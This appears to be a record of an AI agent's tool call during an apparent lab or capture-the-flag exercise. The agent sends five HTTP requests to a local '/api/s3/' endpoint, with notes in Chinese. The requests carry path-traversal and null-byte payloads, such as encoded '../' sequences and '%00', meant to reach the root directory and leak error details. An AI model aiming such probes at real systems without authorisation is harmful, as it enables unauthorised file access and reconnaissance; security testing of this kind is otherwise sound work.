# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dot_dir","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%2e"},"reason":"读取 base 目录本身触发 EISDIR 错误信息","tool_name":"do_http_request"},{"identifier":"gold_up","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/gold%2f.."},"reason":"归一化为 base 目录","tool_name":"do_http_request"},{"identifier":"slash_only","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%2f"},"reason":"读取根目录","tool_name":"do_http_request"},{"identifier":"nullbyte","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/front_image_1.jpeg%00.txt"},"reason":"空字节测试错误泄露","tool_name":"do_http_request"},{"identifier":"devnull","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2f..%2fdev%2fnull%2fx"},"reason":"错误路径类型探测","tool_name":"do_http_request"}],"identifier":"error_probe"}
```

